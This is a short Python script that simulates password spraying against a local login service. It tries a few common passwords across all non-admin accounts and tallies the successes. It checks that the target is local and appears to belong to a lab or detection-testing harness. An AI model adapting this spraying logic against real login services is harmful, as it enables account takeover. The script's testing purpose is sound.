"""Password spraying: one IP, a couple of very common passwords against every account."""
import argparse

import requests

import common


def run(ip="203.0.113.20", n_passwords=2, base_url=common.BASE_URL):
    common.assert_local(base_url)
    users = [a["username"] for a in common.load_accounts() if a["role"] != "admin"]
    tally, sess = common.Tally("spraying"), requests.Session()
    cracked = set()
    for pw in common.load_common_passwords()[:n_passwords]:   # outer loop = password: low-and-slow per account
        for u in users:
            if u in cracked:
                continue
            result, _ = common.attempt(sess, u, pw, ip, "spraying", base_url)
            tally.add(result, u)
            if result == "success":
                cracked.add(u)
    return tally.report()


if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("--ip", default="203.0.113.20")
    ap.add_argument("--passwords", type=int, default=2)
    a = ap.parse_args()
    run(a.ip, a.passwords)
